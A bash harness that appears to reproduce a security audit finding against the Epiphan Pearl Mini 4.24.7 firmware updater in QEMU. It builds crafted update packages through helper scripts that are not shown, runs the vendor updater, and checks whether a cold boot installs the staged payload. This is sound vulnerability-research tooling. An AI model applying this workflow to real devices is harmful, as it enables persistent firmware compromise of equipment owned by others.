#!/usr/bin/env bash
# Reproduce the B05-06 full-system emulation (Epiphan Pearl Mini 4.24.7, x86_64).
# Run on the Tsinghua server from any directory; needs QEMU with KVM, mkfs.ext4, debugfs, curl.
# Everything stays inside report_dir/_work/repro and is overwritten on each run. One VM at a time.
#
#   bash poc/reproduce.sh [firmware.bfrm]        # default: the downloads/batch_05 sample
#
# boot1: vendor /sbin/up2date is run as root on (A) a negative-control package and (B) the PoC
#        package; boot2: cold boot, the stock /init activates what up2date staged in /boot.
set -euo pipefail
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
R=$(cd "$(dirname "$0")/.." && pwd)
FW=${1:-$HOME/FirmwareUpdateAudit/downloads/batch_05/epiphan/frm-4-24-7-PearlMini-261110_79698d4-G3.bfrm}
W=$R/_work/repro
rm -rf "$W"
mkdir -p "$W/fw" "$W/poc" "$W/pocx" "$W/emu"

echo "== 1. unpack the official package (read-only input) =="
sha256sum "$FW" | tee "$W/sample.sha256"
tar -tvf "$FW"
tar --no-same-owner --no-same-permissions -xf "$FW" -C "$W/fw" \
    VERSIONS grub.cfg md5sum linux rootfs.sfs bootlogo.ppm up2date.pre
cat "$W/fw/md5sum"

echo "== 2. build the crafted packages =="
python3 -I "$R/poc/build_poc.py" "$FW" "$W/poc" | tee "$W/poc_build.txt"

echo "== 3. build the test disk =="
python3 -I "$R/poc/mkdisk.py" "$W/fw" "$W/poc" "$R/poc" "$W" | tee "$W/disk.log"

echo "== 4. boot 1: stock kernel + initramfs + rootfs, lab hook runs the vendor updater =="
timeout 330 python3 -I "$R/poc/run_vm.py" boot1 "$W" "$W/emu" | tee "$W/emu/boot1.log"

echo "== 5. boot 2: cold boot, stock /init installs what up2date staged =="
timeout 330 python3 -I "$R/poc/run_vm.py" boot2 "$W" "$W/emu" | tee "$W/emu/boot2.log"

echo "== 6. read both partitions back from the host =="
tar -xf "$W/poc/b05-06-poc.bfrm" -C "$W/pocx" rootfs.sfs
python3 -I "$R/poc/readback.py" "$W" "$W/emu" "$W/pocx/rootfs.sfs" | tee "$W/emu/readback.txt"

echo "== 7. no VM left behind =="
if pgrep -a qemu-system | grep -q B05-06; then echo "B05-06 QEMU still running!" >&2; exit 1; fi
echo "no B05-06 QEMU process; evidence in $W/emu"
